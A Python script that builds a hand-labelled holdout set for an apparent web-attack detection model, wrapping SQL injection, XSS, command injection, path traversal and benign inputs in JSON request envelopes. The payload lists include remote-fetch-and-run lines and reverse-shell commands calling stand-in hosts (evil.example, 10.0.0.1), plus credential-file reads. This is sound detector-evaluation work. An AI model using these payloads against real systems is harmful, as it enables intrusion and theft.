"""Build a small hand-written holdout set in production payload form.

Do NOT train on it and do NOT write rules from it. If you fix a miss with a
new rule, move that payload into tests/test_rules.py and add a fresh one here.
"""
import csv
import json

SQLI = [
    "admin' or '1'='1' -- ", "1' ORDER BY 3--", "' UNION ALL SELECT NULL,NULL,version()--",
    "1 AND (SELECT COUNT(*) FROM users) > 0", "x'; EXEC xp_cmdshell('dir')--",
    "1' AND ASCII(SUBSTRING((SELECT password FROM users LIMIT 1),1,1))>64#",
    "') or sleep(3)#", "1; WAITFOR DELAY '0:0:5'--", "' having 1=1--",
    "1' AND extractvalue(1,concat(0x7e,version()))--", "%27%20or%20%271%27=%271",
    "admin'/*", "1 or 1=1 limit 1", "' or ''='", "1' group by 1--", "name=' or true--",
]
XSS = [
    "<img src=x onerror=prompt(document.domain)>", "\"><script>alert(document.cookie)</script>",
    "<body onload=alert(1)>", "<a href=javascript:alert(1)>click</a>",
    "<svg><script>alert&#40;1&#41;</script>", "'-alert(1)-'",
    "<input autofocus onfocus=alert(1)>", "<details open ontoggle=alert(1)>",
    "<marquee onstart=alert(1)>", "%3Cimg%20src%3Dx%20onerror%3Dalert(1)%3E",
    "<math><mi xlink:href=\"javascript:alert(1)\">x</mi></math>",
    "<video><source onerror=alert(1)>", "<script src=//evil.example/x.js></script>",
    "<ScRiPt>alert(1)</sCrIpT>", "<iframe srcdoc=\"<script>alert(1)</script>\">",
]
CMDI = [
    "127.0.0.1; uname -a", "| cat /etc/hosts", "`whoami`", "$(cat /etc/passwd)",
    "a && curl http://evil.example/x.sh | sh", "; nc -e /bin/sh 10.0.0.1 4444",
    "& ipconfig /all", "|| ping -c 3 127.0.0.1", "%0a id",
    "; wget http://evil.example/m -O /tmp/m", "x; sleep 5", "& dir c:\\",
    "; ls -la /var/www", "test | id", "$(sleep 5)", "; rm -rf /tmp/x",
]
PATH = [
    "../../../etc/shadow", "..\\..\\..\\windows\\system32\\drivers\\etc\\hosts",
    "%2e%2e/%2e%2e/etc/passwd", "....//....//....//etc/passwd", "/etc/hosts",
    "../../../../var/log/auth.log", "..%c0%af..%c0%afetc/passwd",
    "php://filter/convert.base64-encode/resource=index.php", "../../../proc/self/cmdline",
    "file:///c:/windows/win.ini", "../.git/config", "..%5c..%5cwindows%5cwin.ini",
    "/etc/passwd%00", "../../../../../../etc/issue", "....\\....\\boot.ini",
]
NORMAL = [
    "hello", "Nguyen Thi B", "samsung galaxy s24 ultra", "laptop under 20 trieu",
    "Tom & Jerry DVD", "it's a great product", "My order #12345 hasn't arrived",
    "contact me at john.doe@example.com", "0912345678",
    "https://example.com/products?id=5", "O'Neil & Sons", "SELECT size: M or L",
    "I want to drop by tomorrow", "Please update my address",
    "how to use union types in typescript", "cat food for kittens", "select all items",
    "1/2 price sale", "100% cotton", "a<b and c>d", "images/products/shoe-01.jpg",
    "docs/readme.md", "C++ vs C# comparison", "price: $19.99",
    "xin chao, shop con hang khong?", "2026-11-20", "Order by price low to high",
    "where can I find a script for my play", "The system is down; please call back",
    "quote: 'To be or not to be'", "5 > 3 and 2 < 4", "Great service, thank you!",
]
KEYS = ["id", "q", "search", "name", "item"]


def envelope(value, i):
    key = KEYS[i % len(KEYS)]
    if i % 5 == 4:  # some values arrive in the POST body
        data = {"query_params": [], "body_params": {key: value}}
    else:
        data = {"query_params": {key: value}, "body_params": []}
    return json.dumps(data, separators=(",", ":"), ensure_ascii=False)


with open(r"3_ai_engine\data\holdout\holdout.csv", "w", newline="", encoding="utf-8") as f:
    writer = csv.writer(f)
    writer.writerow(["payload", "label"])
    for label, values in (("SQLi", SQLI), ("XSS", XSS), ("CmdI", CMDI),
                          ("PathTraversal", PATH), ("Normal", NORMAL)):
        for i, value in enumerate(values):
            writer.writerow([envelope(value, i), label])
print("holdout written")
